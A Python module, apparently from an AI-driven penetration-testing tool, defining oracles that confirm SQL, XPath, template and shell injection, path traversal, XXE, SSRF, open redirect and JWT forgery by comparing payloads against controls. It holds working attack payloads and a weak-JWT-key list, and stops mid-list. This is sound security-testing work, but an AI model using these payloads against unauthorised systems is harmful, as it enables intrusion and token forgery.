"""Deterministic oracles: code, not the model, decides whether a weakness is real, from requests it sends itself.

The model forms a hypothesis ("this parameter is reflected unescaped", "this one is injectable", "any user can read this object") and asks
for the oracle; the oracle sends a payload AND a control that differ in one thing, repeats, and answers from the responses alone. A finding
that cites an oracle's requests is `exploited` because the oracle confirmed it, not because the model said so.

Ideas (nothing copied; rewritten here): pentest-ai (MIT, 0xSteph/pentest-ai `engine/oracles.py`: control twins, an unescaped-reflection check
whose receipt kind says only what was proven, boolean-blind TRUE/FALSE bodies, N/N repeats), NeuroSploit (MIT, JoasASantos/NeuroSploit
`crates/harness/src/validation.rs`: a baseline/attack pair judged by an error signature, a status change, a length ratio or a delay, reproduced;
IDOR needs two identities and rejects a login page that returns 200), and graphql-cop (MIT, dolevf/graphql-cop `lib/tests/`: the two GraphQL
checks - `info_introspect.py`'s `__schema` query, `info_get_based_mutation.py`'s mutation-over-GET - rewritten here with a control added, since
graphql-cop's own checks have none. A second round (2026-11-14) added `trusted_header_bypass`, `host_header_poisoning`, `mass_assignment`,
`stored_xss`, `sequential_idor` from pentest-ai (MIT, 0xSteph/pentest-ai `engine/oracles.py`: a with/without-header differential for a trusted
header, a poisoned/legitimate differential for a host-header override, a privileged-vs-control differential on re-read for mass assignment, a
raw-vs-escaped canary surviving a store-then-read round trip for stored XSS, and distinct-content-from-one-session for sequential IDOR) - ideas
only, rewritten here over this file's own `send`/`Resp` shape rather than pentest-ai's `recipe`/`session`/async one; see each function's
docstring. A miss is `not_confirmed`, never "refuted": state changes, filters differ.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import os
import pickle
import re
import time
import uuid
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from typing import Callable

REPEATS = 2
LENGTH_RATIO = 0.10            # a body that differs by at least this share counts as different
SIMILAR = 0.60                 # two bodies at least this alike (token overlap) are "the same content"
ERROR_SIGNATURES = re.compile(
    r"(?:you have an error in your sql syntax|sqlite3?\.(?:operational|programming)error|unrecognized token|unterminated quoted string|"
    r"syntax error at or near|ora-\d{5}|pg_query\(\)|psycopg2?\.\w*error|sqlstate\[|odbc .{0,40}driver|near \"[^\"]*\": syntax error)", re.I)


@dataclass
class Resp:
    status: int
    text: str
    headers: dict = field(default_factory=dict)         # the response headers the transport shows (lower-cased names); empty for a test double


@dataclass
class OracleResult:
    verdict: str                                  # confirmed | not_confirmed
    kind: str                                     # what was proven, in the words of the check (never "XSS verified")
    detail: str
    requests: list[str] = field(default_factory=list)        # request ids the oracle used, for the finding to cite
    # Reusable material a confirmed check produced (a forged token, the key that forged it) - not proof by itself,
    # but something a LATER, independent http_request/run_oracle call at a DIFFERENT entry point can send to show
    # the vulnerability's real, connected impact, instead of stopping at "this one check passed". Idea: ARTEX's
    # (BaaRai/ARTEX, AGPL-3.0, read-only - no code copied) exploration graph, where a fact a worker produces is
    # anchored and stays reachable for a later step rather than sealed inside the check that found it. Empty for
    # every oracle that confirms a weakness without producing something reusable elsewhere (most of them).
    artifact: dict = field(default_factory=dict)

    def as_dict(self) -> dict:
        return {"verdict": self.verdict, "kind": self.kind, "detail": self.detail, "request_ids": self.requests,
                "artifact": self.artifact,
                "note": "" if self.verdict == "confirmed" else "not confirmed means this check did not show it, not that it is safe"}


def canary() -> str:
    """A marker minted per call, so one that appears in a response cannot be left over from an earlier test."""
    return "sx" + uuid.uuid4().hex[:10]


def _tokens(text: str) -> set[str]:
    return set(re.findall(r"[A-Za-z0-9_]{3,}", text.lower()))


def similarity(a: str, b: str) -> float:
    """Token overlap (Jaccard): 1.0 for the same words, near 0 for unrelated pages."""
    ta, tb = _tokens(a), _tokens(b)
    return len(ta & tb) / len(ta | tb) if ta | tb else 1.0


def differs(a: Resp, b: Resp) -> bool:
    """Status, length, or at least a few words differ (a response of near-identical length but different content, e.g. one JSON record swapped for another with the same
    field lengths, is still different; length alone missed this on a real target)."""
    return _differs_by(a, b, LENGTH_RATIO)


_HTML_MEDIA = ("text/html", "application/xhtml+xml")


def _non_html_media(resp: Resp) -> str | None:
    """The response's declared Content-Type (lowercased, parameters stripped) if it is one a browser does NOT render as HTML -
    None when there is no Content-Type at all, or it is text/html or application/xhtml+xml. Shared by `reflection` and
    `stored_xss`: a raw tag sitting in a JSON or plain-text body is not rendered by a browser, whatever request produced it."""
    media = resp.headers.get("content-type", "").split(";")[0].strip().lower()
    return media if media and media not in _HTML_MEDIA else None


def reflection(send: Callable[[str], Resp], repeats: int = REPEATS) -> OracleResult:
    """`send(value)` puts `value` in the parameter under test and returns the response. Twin: a raw tag around a fresh canary, and the canary
    alone. Confirmed only if the control shows the value is reflected at all and the tag comes back RAW (not as `&lt;`) every time."""
    for _ in range(repeats):
        c = canary()
        tag, plain = f"<{c}>", c
        a, b = send(tag), send(plain)
        if plain not in b.text:
            return OracleResult("not_confirmed", "unescaped_reflection", "the control value is not reflected in the response at all")
        if tag not in a.text:
            how = "HTML-escaped" if f"&lt;{c}" in a.text else "removed or altered"
            return OracleResult("not_confirmed", "unescaped_reflection", f"the value is reflected but the tag comes back {how}")
        media = _non_html_media(a)
        if media:
            return OracleResult("not_confirmed", "unescaped_reflection",
                                f"the tag comes back raw but the response is `{media}`, which a browser does not render as HTML (a page that inserts it later is a different finding)")
    return OracleResult("confirmed", "unescaped_reflection",
                        f"a raw tag around a fresh canary came back unescaped {repeats}/{repeats} times and the control without angle brackets was "
                        "reflected too; this shows the output is not encoded, not that script runs in a browser")


MAX_NOISE = 0.25               # a page whose length moves by more than this on its own cannot carry a length differential
NOISE_SAMPLES = 4


def _relative_length_gap(a: Resp, b: Resp) -> float:
    return abs(len(a.text) - len(b.text)) / max(len(a.text), len(b.text), 1)


def _noise(send: Callable[[str], Resp], base: str, first: Resp, extra: int = NOISE_SAMPLES) -> float:
    """How much the baseline answers differ from each other: the largest relative length gap to the first answer, 1.0 if a status ever changes. A page whose length moves by itself (a timestamp, a rotating
    advert, a random token) makes "the TRUE answer matches the baseline and the FALSE one differs" happen by chance: on pages whose length varies at random, the one-sample check confirmed 3.5% to 11.6% of the
    time with no vulnerability at all."""
    worst = 0.0
    for _ in range(extra):
        again = send(base)
        if again.status != first.status:
            return 1.0
        worst = max(worst, _relative_length_gap(first, again))
    return worst


def _word_gap(a: Resp, b: Resp) -> int:
    """How many distinct words occur in only one of the two answers."""
    return len(_tokens(a.text) ^ _tokens(b.text))


def _word_noise(send: Callable[[str], Resp], base: str, first: Resp, extra: int = NOISE_SAMPLES) -> int:
    """The most words the baseline changes by on its own; -1 when every sample is byte-identical (a static page: then ANY change under a condition is signal, provided the TRUE answer is identical too)."""
    again = [send(base) for _ in range(extra)]
    if all(r.text == first.text and r.status == first.status for r in again):
        return -1
    return max(_word_gap(first, r) for r in again)


MIN_WORD_GAP = 3               # a page with a large frame can change by only a few words (an empty result list on a big page differs by 1-2% in length)


def _differs_by(a: Resp, b: Resp, margin: float, word_noise: int = 0, echoed: str = "") -> bool:
    """Different if the status moves, the length moves past the margin, or enough words appear in one answer only; the word bar is set above what the page changes by on its own."""
    if a.status != b.status or _relative_length_gap(a, b) >= margin:
        return True
    if word_noise < 0:                                         # static baseline: the tiniest change counts ("isCarPresent": true -> false is 2 words on a 23-byte page)
        return bool((_tokens(a.text) ^ _tokens(b.text)) - _tokens(echoed))     # words the page itself changed, not the payload a reflecting page prints back
    return _word_gap(a, b) >= max(MIN_WORD_GAP, 3 * word_noise + 1)


def sql_boolean(send: Callable[[str], Resp], base: str, repeats: int = REPEATS) -> OracleResult:
    """`send(value)`. Baseline `base`; TRUE and FALSE conditions appended in a quoted and in a numeric context. Confirmed if the TRUE answer
    matches the baseline while the FALSE answer differs from it (status or length), every time. An SQL error that appears only under attack
    is the other kind, `sql_error_signature`."""
    base_resp = send(base)
    if ERROR_SIGNATURES.search(base_resp.text):
        return OracleResult("not_confirmed", "boolean_differential", "the baseline itself already shows a database error; no clean comparison")
    noise = _noise(send, base, base_resp)
    if noise > MAX_NOISE:
        return OracleResult("not_confirmed", "boolean_differential", f"the baseline answers differently from one request to the next (length moves by {noise:.0%}), so a difference between the TRUE and FALSE answers would prove nothing")
    margin = max(LENGTH_RATIO, 2 * noise)                      # a difference must clearly exceed the page's own movement
    wn = _word_noise(send, base, base_resp)
    for true_v, false_v in ((f"{base}' AND '1'='1", f"{base}' AND '1'='2"), (f"{base} AND 1=1", f"{base} AND 1=2")):
        separated = True
        for _ in range(repeats):
            t, f = send(true_v), send(false_v)
            for r in (t, f):
                m = ERROR_SIGNATURES.search(r.text)
                if m:
                    return OracleResult("confirmed", "sql_error_signature",
                                        f"a database error ({m.group(0)[:60]!r}) appears under the attack value and not in the baseline")
            if _differs_by(base_resp, t, margin, max(wn, 0)) or not _differs_by(t, f, margin, wn, true_v + " " + false_v):
                separated = False
                break
        if separated:
            return OracleResult("confirmed", "boolean_differential",
                                f"the TRUE condition ({true_v!r}) answers like the baseline and the FALSE one ({false_v!r}) differs from it, "
                                f"{repeats}/{repeats} times")
    return OracleResult("not_confirmed", "boolean_differential", "no TRUE/FALSE pair separated from each other against the baseline")


def cross_identity_read(owner: Callable[[], Resp], other: Callable[[], Resp], control: Callable[[], Resp], repeats: int = REPEATS) -> OracleResult:
    """`owner()` reads the object as the identity it belongs to, `other()` reads the same object as a different identity, `control()` reads an id
    that does not exist as that other identity. Confirmed if the other identity gets a 2xx whose content is like the owner's (not a login page or
    an error shell: the control must differ from it) every time."""
    own = owner()
    if not 200 <= own.status < 300:
        return OracleResult("not_confirmed", "cross_identity_read", f"the owner could not read its own object (status {own.status})")
    for _ in range(repeats):
        o, c = other(), control()
        if not 200 <= o.status < 300:
            return OracleResult("not_confirmed", "cross_identity_read", f"the other identity was refused (status {o.status})")
        if similarity(own.text, o.text) < SIMILAR:
            return OracleResult("not_confirmed", "cross_identity_read", "the other identity got a page unlike the owner's object")
        if similarity(c.text, o.text) >= 0.95 and c.status == o.status:
            return OracleResult("not_confirmed", "cross_identity_read",
                                "a request for an id that does not exist answers the same way: the response does not depend on the object")
    return OracleResult("confirmed", "cross_identity_read",
                        f"a different identity read the owner's object ({repeats}/{repeats} times, content like the owner's, unlike a non-existent id's)")


def template_injection(send: Callable[[str], Resp], repeats: int = REPEATS) -> OracleResult:
    """`send(value)`. Server-side template injection: an arithmetic expression in four template syntaxes with two fresh random factors, against a control that has the same
    text but `x` where the operator is, which no engine evaluates. Confirmed when the PRODUCT appears for the expression and not for the control (the product of two fresh
    3-digit numbers does not occur by chance), every time. A page that merely echoes the input shows the factors, never the product."""
    import random
    for _ in range(repeats):
        a, b = random.randint(101, 499), random.randint(101, 499)
        product = str(a * b)
        base = send("secai-baseline")
        if product in base.text:
            return OracleResult("not_confirmed", "template_expression_evaluated", "the product already appears in the baseline response; no clean comparison")
        for syntax in ("{{%s*%s}}", "${%s*%s}", "<%%= %s*%s %%>", "#{%s*%s}"):
            expr = syntax % (a, b)
            hit, ctrl = send(expr), send(expr.replace("*", "x"))
            if product in hit.text and product not in ctrl.text:
                if product not in send(expr).text:     # must hold again, not on one lucky response
                    continue
                return OracleResult("confirmed", "template_expression_evaluated",
                                    f"{expr!r} came back as {product} and its control {expr.replace('*', 'x')!r} did not: the value is evaluated by a template engine")
    return OracleResult("not_confirmed", "template_expression_evaluated", "no arithmetic expression in any of four template syntaxes was evaluated")


# Shell injection separators, tried in turn since a filter may block one and not another: statement (`;`), pipe, two forms of conditional chaining, command substitution
# (backtick and `$()`), a bare newline, and the `cmd.exe` separator with its own arithmetic syntax (`set /a`) for a Windows target. Attack forms, not creative text.
_SHELL_FORMS = ["; echo $(({a}*{b}))", "| echo $(({a}*{b}))", "&& echo $(({a}*{b}))", "& echo $(({a}*{b}))", "` echo $(({a}*{b}))`", "$(echo $(({a}*{b})))", "\necho $(({a}*{b}))",
                "$(({a}*{b}))", "& set /a {a}*{b}"]


def command_injection(send: Callable[[str], Resp], repeats: int = REPEATS) -> OracleResult:
    """`send(value)`. The value is substituted into an argument the target passes to a shell. A shell-arithmetic expression after an injection separator multiplies two fresh
    random numbers that do not appear in the payload's own text; confirmed when the PRODUCT comes back in the response and the same syntax with the operator disabled (so the
    shell has no expression to evaluate) does not, every time. A page that merely echoes the value back shows the separator and the two factors, never their product, so
    reflection alone cannot confirm this; only a shell that actually ran the injected command can."""
    import random
    base = send("secai-baseline")
    for _ in range(repeats):
        a, b = random.randint(101, 499), random.randint(101, 499)
        product = str(a * b)
        if product in base.text:
            continue                                          # an unlucky collision with this pair; try another rather than failing the whole probe
        for form in _SHELL_FORMS:
            expr, neutral = form.format(a=a, b=b), form.format(a=a, b=b).replace("*", "x")
            hit, ctrl = send(expr), send(neutral)
            if product in hit.text and product not in ctrl.text:
                again = send(expr)
                if product in again.text:
                    return OracleResult("confirmed", "shell_command_evaluated",
                                        f"{expr!r} returned {product} (the product of two numbers chosen for this run), twice, and the same syntax with its operator "
                                        f"disabled did not: a shell ran the injected command")
    return OracleResult("not_confirmed", "shell_command_evaluated", "no injection separator caused an injected arithmetic expression to be evaluated by a shell")


# Forms a filter may let through where a plain "//host" or "https://host" is blocked. Attack strings, not creative text: see module docstring and THIRD_PARTY_NOTICES.md
# ("Path and redirect payload corpora"). `{host}` is substituted; a scheme-relative and a backslash form are tried first since they work unmodified against most parsers.
_REDIRECT_FORMS = ["//{host}/x", "https://{host}/x", "https:/{host}/x", "/\\{host}/x", "\\/{host}/x", "https://trusted.example@{host}/x", "https://trusted.example.{host}/x",
                   "/https://{host}/x", "https:{host}/x"]


def _redirect_host(location: str) -> str | None:
    """The host a browser would go to for this Location value, or None if it stays on the same site. Browsers treat a
    backslash as a slash in http(s) URLs and accept "https:/host" and "https:host" for a special scheme, so a server
    that echoes those forms verbatim does redirect off-site; urlparse() reads them as a path (hostname None), which
    made 5 of the 9 forms below unable to ever confirm (found 2026-12-07)."""
    s = location.strip().replace("\\", "/")
    m = re.match(r"(?i)^(https?):/*", s)
    if m:
        rest = s[m.end():]
    elif s.startswith("//"):
        rest = s[2:]
    else:
        return None
    host = rest.split("/")[0].split("?")[0].split("#")[0].rsplit("@", 1)[-1].split(":")[0]
    return host.lower() or None


def _is_attacker_host(location: str, host: str) -> bool:
    got = _redirect_host(location)
    return got is not None and (got == host or got.endswith("." + host))    # a subdomain of the attacker's host is the attacker's


def open_redirect(send: Callable[[str], Resp], repeats: int = REPEATS) -> OracleResult:
    """`send(value)`. Several forms of a URL on a fresh unreachable host (plain, scheme-relative, backslash, embedded-credential, suffixed), tried in turn since a filter that
    blocks one form may let another through. Confirmed when a response is a redirect (3xx) whose Location header points at that host, and a control (a relative path) does
    not, every time. Redirects are never followed, so the check reads the header the server sent."""
    for _ in range(repeats):
        host = f"{canary()}.example"
        ctrl = send("/secai-local-path")
        if _is_attacker_host((ctrl.headers or {}).get("location", ""), host):
            return OracleResult("not_confirmed", "redirect_to_attacker_host", "the control also redirected to that host")
        hit_form = None
        for form in _REDIRECT_FORMS:
            hit = send(form.format(host=host))
            loc = (hit.headers or {}).get("location", "")
            if 300 <= hit.status < 400 and _is_attacker_host(loc, host):
                hit_form = (form, loc)
                break
        if hit_form is None:
            return OracleResult("not_confirmed", "redirect_to_attacker_host", f"no form of a URL on the supplied host ({len(_REDIRECT_FORMS)} tried) produced a redirect to it")
    form, loc = hit_form
    return OracleResult("confirmed", "redirect_to_attacker_host",
                        f"{form.format(host='<host>')!r} redirected to a host the request supplied ({repeats}/{repeats} times, Location {loc[:80]!r}); the control path stayed local")


# `root:...:0:0:` is a distinctive /etc/passwd signature. Anchored not to the line start but to a non-word
# boundary, so it still matches when the file's content is reflected INLINE inside a tag or quote
# (`<data>root:x:0:0:...`, as an XXE that serialises the parsed document does - DSVW) and not just at the start
# of its own line; `proot:x:0:0:` mid-identifier is still rejected.
_PASSWD = re.compile(r"(?<![A-Za-z0-9_])root:[x*!]?:0:0:")
_WININI = re.compile(r"(?im)^\[(?:fonts|extensions|mci extensions|drivers|boot loader)\]")
_WEBXML = re.compile(r"</web-app>", re.I)

# Traversal depths and encodings a filter may block differently (plain, doubled, URL-encoded, double-encoded, overlong UTF-8, Windows, semicolon for some reverse proxies,
# and the file: scheme). Attack strings, not creative text: see module docstring and THIRD_PARTY_NOTICES.md ("Path and redirect payload corpora").
_DEPTHS = (1, 2, 3, 4, 6, 8, 10, 12)
_UP = {"plain": "../", "doubled": "....//", "encoded": "%2e%2e%2f", "double_encoded": "%252e%252e%252f", "overlong_utf8": "%c0%ae%c0%ae%c0%af", "semicolon": "..;/", "backslash": "..\\"}
_TARGETS = ("etc/passwd", "windows/win.ini", "windows/system.ini", "WEB-INF/web.xml")

# File names an application serves itself (config, logs, dependency manifests, VCS metadata) that a traversal reaching outside its intended folder may expose even where no
# OS file is reachable (a classpath-packaged app, a container with no /etc/passwd read access). A name existing here and not under the canary control is the proof; the
# oracle does not need to recognise what the file contains. Cross-language on purpose: any one of these existing is still evidence of the same weakness.
_SENSITIVE_NAMES = ("application.properties", "application.yml", "appsettings.json", "web.xml", ".env", "config.php", "wp-config.php", "settings.py", "docker-compose.yml",
                    ".git/config", "package.json", "requirements.txt", "log4j2.xml")


def _traversal_payloads() -> list[str]:
    out = ["/etc/passwd", "file:///etc/passwd"]
    for up in _UP.values():
        for depth in (8, 12):
            for target in _TARGETS:
                out.append(up * depth + target)
    return out


def path_traversal(send: Callable[[str], Resp], repeats: int = REPEATS) -> OracleResult:
    """`send(value)`. Traversal sequences at several depths and encodings toward an OS file or WEB-INF/web.xml; confirmed when the response holds that file's own content (its
    first entry, section header or closing tag) and neither the baseline nor a control naming a file that does not exist does, every time: the file's own content is the
    proof. Where the server has no such OS file to read (a classpath-packaged app, a minimal container), a second check tries the server's own config and manifest files at
    the same depths against a canary name that cannot exist: confirmed if a named file comes back and the canary does not, every time, at the same depth and nowhere else."""
    base = send("secai-baseline.txt")
    if _PASSWD.search(base.text) or _WININI.search(base.text) or _WEBXML.search(base.text):
        return OracleResult("not_confirmed", "file_content_outside_the_base_directory", "the baseline response already holds such content")
    for _ in range(repeats):
        c = canary()
        ctrl = send("../" * 8 + f"etc/{c}")
        if _PASSWD.search(ctrl.text) or _WININI.search(ctrl.text) or _WEBXML.search(ctrl.text):
            return OracleResult("not_confirmed", "file_content_outside_the_base_directory", "a control that names a file that does not exist also returned such content")
        for pl in _traversal_payloads():
            r = send(pl)
            if _PASSWD.search(r.text) or _WININI.search(r.text) or _WEBXML.search(r.text):
                again = send(pl)
                if _PASSWD.search(again.text) or _WININI.search(again.text) or _WEBXML.search(again.text):
                    return OracleResult("confirmed", "file_content_outside_the_base_directory",
                                        f"{pl!r} returned the content of a system file, twice, and the control for a file that does not exist did not")
    for depth in _DEPTHS:
        up = "../" * depth
        c = canary()
        miss_a, miss_b = send(up + f"{c}.properties"), send(up + f"{c}-two.properties")
        if _differs_by(miss_a, miss_b, LENGTH_RATIO):
            continue                                                    # this depth already varies between two names that both do not exist: no clean comparison
        for name in _SENSITIVE_NAMES:
            hit = send(up + name)
            if not _differs_by(hit, miss_a, LENGTH_RATIO) or hit.status >= 400:
                continue
            again, miss_again = send(up + name), send(up + f"{canary()}.properties")
            if _differs_by(again, miss_again, LENGTH_RATIO) and not _differs_by(again, hit, LENGTH_RATIO):
                return OracleResult("confirmed", "file_exists_outside_the_base_directory",
                                    f"{up + name!r} answered differently from a file name that cannot exist at the same depth, twice; nothing about the content was assumed")
    return OracleResult("not_confirmed", "file_content_outside_the_base_directory", "no traversal payload returned file content, and no named file answered differently from a miss at the same depth")


def path_traversal_known_file(send: Callable[[str], Resp], target_path: str, marker: str, repeats: int = REPEATS) -> OracleResult:
    """`send(value)`. For an app whose traversal is confined to its OWN source tree - no OS file (/etc/passwd,
    win.ini) and none of `path_traversal`'s generic sensitive names reachable either (measured on OWASP
    VulnerableApp, 2026-11-10: 0/12 confirmed, not an oracle bug - its traversal never leaves the app's own
    directory, so neither check above has anything to find). Here the model instead names `target_path`, a file
    it already knows is real - found some OTHER way (a static listing, `run_in_target`, a public endpoint), never
    the file this traversal is hypothesised to reach blind - and `marker`, a literal snippet it already knows that
    file's content holds. Traversal sequences at several depths and encodings (the same ones `path_traversal`
    tries) are built toward `target_path`; confirmed when the response holds `marker` and a control at the SAME
    depth naming a file that cannot exist does not, every time - the same already-known-marker discipline
    `mass_assignment`/`sequential_idor` use, over a path the model supplies instead of a fixed name list."""
    if marker in send("secai-baseline.txt").text:
        return OracleResult("not_confirmed", "file_content_outside_the_base_directory", "the baseline response already holds the marker")
    # Control (added 2026-12-07): the file named directly, with no traversal. If that already returns the marker, the
    # file is inside what the endpoint serves anyway, and a server that strips "../" would turn every payload below into
    # this same request - a marker in its response would prove nothing about leaving the base directory.
    if marker in send(target_path).text:
        return OracleResult("not_confirmed", "file_content_outside_the_base_directory",
                            "the file is returned when named directly, without any traversal: it is not outside what this endpoint serves")
    for depth in _DEPTHS:
        for up in _UP.values():
            ctrl = send(up * depth + f"{canary()}.properties")
            if marker in ctrl.text:
                continue                                           # a miss at this depth already shows the marker: no clean comparison
            hit = send(up * depth + target_path)
            if marker in hit.text:
                again = send(up * depth + target_path)
                if marker in again.text:
                    return OracleResult("confirmed", "file_content_outside_the_base_directory",
                                        f"{up * depth + target_path!r} returned the known marker, twice, and a file name that cannot exist "
                                        "at the same depth did not")
    return OracleResult("not_confirmed", "file_content_outside_the_base_directory",
                        "no traversal sequence toward the known file returned its marker, at any depth or encoding tried")


def xxe(send: Callable[[str], Resp], repeats: int = REPEATS) -> OracleResult:
    """`send(value)`; the value is an XML document. An external entity naming /etc/passwd, against a control whose entity names a file that does not exist. Confirmed when the
    response holds the first entry of the password file for the real entity and not for the control, every time: the parser read a local file because the document said so.
    Entity expansion of a plain string is not tested, since a page that echoes the raw document also shows it."""
    c0 = canary()
    base = send(f'<?xml version="1.0"?><!DOCTYPE data [<!ENTITY x SYSTEM "file:///etc/{c0}">]><data>&x;</data>')
    if _PASSWD.search(base.text):
        return OracleResult("not_confirmed", "file_content_via_xml_entity", "the control (a file that does not exist) already returned password-file content")
    for _ in range(repeats):
        for root in ("data", "root"):
            hit = send(f'<?xml version="1.0"?><!DOCTYPE {root} [<!ENTITY x SYSTEM "file:///etc/passwd">]><{root}>&x;</{root}>')
            if _PASSWD.search(hit.text):
                again, ctrl = send(f'<?xml version="1.0"?><!DOCTYPE {root} [<!ENTITY x SYSTEM "file:///etc/passwd">]><{root}>&x;</{root}>'), \
                              send(f'<?xml version="1.0"?><!DOCTYPE {root} [<!ENTITY x SYSTEM "file:///etc/{canary()}">]><{root}>&x;</{root}>')
                if _PASSWD.search(again.text) and not _PASSWD.search(ctrl.text):
                    return OracleResult("confirmed", "file_content_via_xml_entity",
                                        "an XML document declaring an external entity for /etc/passwd got the file's content back, twice; the same document naming a file "
                                        "that does not exist did not")
    return OracleResult("not_confirmed", "file_content_via_xml_entity", "no external-entity document returned the content of a system file")


XPATH_ERRORS = re.compile(r"(?:xpath(?:eval)?error|invalid xpath|xpath syntax error|javax\.xml\.xpath|xpathexception|simplexmlelement::xpath|"
                          r"lxml\.etree\.xpath|unknown xpath|unterminated string in xpath)", re.I)


def xpath_injection(send: Callable[[str], Resp], base: str, repeats: int = REPEATS) -> OracleResult:
    """`send(value)`. The same TRUE/FALSE differential as `sql_boolean`, with XPath conditions (`' or '1'='1`, `' and '1'='2`, and numeric forms), or an XPath error that appears only under
    attack. Confirmed if the TRUE answer is unlike the FALSE one and the FALSE one is like the baseline (nothing matched), every time."""
    base_resp = send(base)
    if XPATH_ERRORS.search(base_resp.text):
        return OracleResult("not_confirmed", "xpath_boolean_differential", "the baseline itself already shows an XPath error; no clean comparison")
    noise = _noise(send, base, base_resp)
    if noise > MAX_NOISE:
        return OracleResult("not_confirmed", "xpath_boolean_differential", f"the baseline answers differently from one request to the next (length moves by {noise:.0%}), so a difference between the TRUE and FALSE answers would prove nothing")
    margin = max(LENGTH_RATIO, 2 * noise)
    wn = _word_noise(send, base, base_resp)
    # A second non-attack reference that matches no record: `base` plus a canary. The FALSE condition has to look
    # like a non-attack response - but "non-attack" can be EITHER the raw baseline OR this non-matching one, and
    # FALSE resembling just one of them is enough. The raw baseline alone is not safe: if the caller passed a
    # value that really exists (DSVW's ?name=dian, CWE-643), the baseline is itself a MATCH, so FALSE (no match)
    # differs from it and a working injection is missed.
    nomatch_resp = send(f"{base}{canary()}")
    for true_v, false_v in ((f"{base}' or '1'='1", f"{base}' and '1'='2"), (f"{base} or 1=1", f"{base} and 1=2")):
        separated = True
        for _ in range(repeats):
            t, f = send(true_v), send(false_v)
            for r in (t, f):
                m = XPATH_ERRORS.search(r.text)
                if m:
                    return OracleResult("confirmed", "xpath_error_signature", f"an XPath error ({m.group(0)[:60]!r}) appears under the attack value and not in the baseline")
            false_is_non_attack = (not _differs_by(base_resp, f, margin, max(wn, 0))
                                   or not _differs_by(nomatch_resp, f, margin, max(wn, 0)))
            if not _differs_by(t, f, margin, wn, true_v + " " + false_v) or not false_is_non_attack:
                separated = False
                break
        if separated:
            return OracleResult("confirmed", "xpath_boolean_differential",
                                f"the TRUE condition ({true_v!r}) answers unlike the FALSE one ({false_v!r}), which answers like a non-matching baseline, {repeats}/{repeats} times")
    return OracleResult("not_confirmed", "xpath_boolean_differential", "no TRUE/FALSE pair separated from each other against a non-matching baseline")


def _contained(home: str, resp: str) -> float:
    """Share of the words of `home` that `resp` holds."""
    th = _tokens(home)
    return len(th & _tokens(resp)) / len(th) if th else 0.0


def ssrf(send: Callable[[str], Resp], home: Resp, ports: list[int], repeats: int = REPEATS) -> OracleResult:
    """`send(url)`; the value is a URL. `home` is the target's own front page, read directly. A loopback URL on the target's own port (127.0.0.1, localhost, [::1]) is sent, against a control URL on
    a host that does not resolve. Confirmed when the response holds most of the words of the target's own page for the loopback URL and not for the control, twice: the server fetched a URL the
    request supplied and returned the body. Only the target itself is asked to fetch, inside the sandbox's isolated network; nothing is aimed at another host."""
    if not 200 <= home.status < 300 or len(_tokens(home.text)) < 12:
        return OracleResult("not_confirmed", "server_fetched_its_own_loopback_url", "the target's own page is too small to compare against")
    for _ in range(repeats):
        ctrl = send(f"http://{canary()}.example/")
        if _contained(home.text, ctrl.text) >= 0.5:
            return OracleResult("not_confirmed", "server_fetched_its_own_loopback_url", "the control URL (a host that does not resolve) also returned the page")
        for port in ports:
            for host in ("127.0.0.1", "localhost", "[::1]"):
                url = f"http://{host}:{port}/"
                if _contained(home.text, send(url).text) >= 0.6 and _contained(home.text, send(url).text) >= 0.6:
                    return OracleResult("confirmed", "server_fetched_its_own_loopback_url",
                                        f"{url} came back with the body of the target's own page, twice, and a URL on a host that does not resolve did not: the server fetches URLs the request supplies")
    return OracleResult("not_confirmed", "server_fetched_its_own_loopback_url", "no loopback URL came back with the target's own page")


def _b64d(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def _b64e(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def forged_tokens(token: str) -> list[tuple[str, str]]:
    """(label, token) for three forgeries of a JWT: algorithm none, a damaged signature, and a changed payload under the old signature. [] when `token` is not a three-part JWT."""
    parts = token.split(".")
    if len(parts) != 3 or not all(parts[:2]):
        return []
    try:
        header, payload = json.loads(_b64d(parts[0])), json.loads(_b64d(parts[1]))
    except (ValueError, json.JSONDecodeError):
        return []
    none_h = _b64e(json.dumps({**header, "alg": "none"}, separators=(",", ":")).encode())
    # Damage the FIRST character: all 6 of its bits are signature bits. The last character of an HS256/RS256 signature carries
    # base64 padding bits, so swapping "A" for "B" there decoded to the SAME signature bytes and a correctly verifying server
    # accepted it - a false "signature not verified" (found reading the code, 2026-12-07).
    bad_sig = ("B" if parts[2][0] == "A" else "A") + parts[2][1:] if parts[2] else "AAAA"
    changed = _b64e(json.dumps({**payload, "secai": canary()}, separators=(",", ":")).encode())
    return [("alg none, no signature", f"{none_h}.{parts[1]}."), ("damaged signature", f"{parts[0]}.{parts[1]}.{bad_sig}"),
            ("changed payload, old signature", f"{parts[0]}.{changed}.{parts[2]}")]


def jwt_signature_not_verified(send: Callable[[str], Resp], token: str, repeats: int = REPEATS) -> OracleResult:
    """`send(token)` sends one request that carries the token. The real token must be accepted (2xx) and a garbage token must be answered differently (else the endpoint does not check
    tokens at all). Confirmed when a forged token (algorithm none, a damaged signature, or a changed payload under the old signature) is answered like the real one and unlike the garbage one, every time."""
    forged = forged_tokens(token)
    if not forged:
        return OracleResult("not_confirmed", "jwt_forged_token_accepted", "the value is not a three-part JWT with a JSON header and payload")
    real, junk = send(token), send("secai.invalid.token")
    if not 200 <= real.status < 300:
        return OracleResult("not_confirmed", "jwt_forged_token_accepted", f"the real token was not accepted at this endpoint (status {real.status})")
    if not differs(real, junk):
        return OracleResult("not_confirmed", "jwt_forged_token_accepted", "a garbage token is answered like the real one: the endpoint does not depend on the token")
    for label, tok in forged:
        ok = True
        for _ in range(repeats):
            r = send(tok)
            if differs(real, r) or not differs(junk, r):
                ok = False
                break
        if ok:
            return OracleResult("confirmed", "jwt_forged_token_accepted", f"a forged token ({label}) was answered like the real one and unlike a garbage token, {repeats}/{repeats} times")
    return OracleResult("not_confirmed", "jwt_forged_token_accepted", "none of the three forged tokens was accepted")


# A short list of signing keys seen as literal defaults or examples in tutorials and starter code (CWE-321, hard-coded cryptographic key): public, well-known strings, not
# a wordlist copied from any one source. Distinct from `jwt_signature_not_verified`: here the signature IS checked, against a key weak enough to be in this list.
_WEAK_JWT_KEYS = ["secret", "secretkey", "your-256-bit-secret", "changeme", "password", "random", "testing", "jwt_secret", "jwt-secret", "mysecretkey", "supersecret",
                  "notasecret", "development", "dev", "key", "1234567890", "qwerty", "admin", "flask", "django-insecure", "this-is-a-secret", "a very secret key",
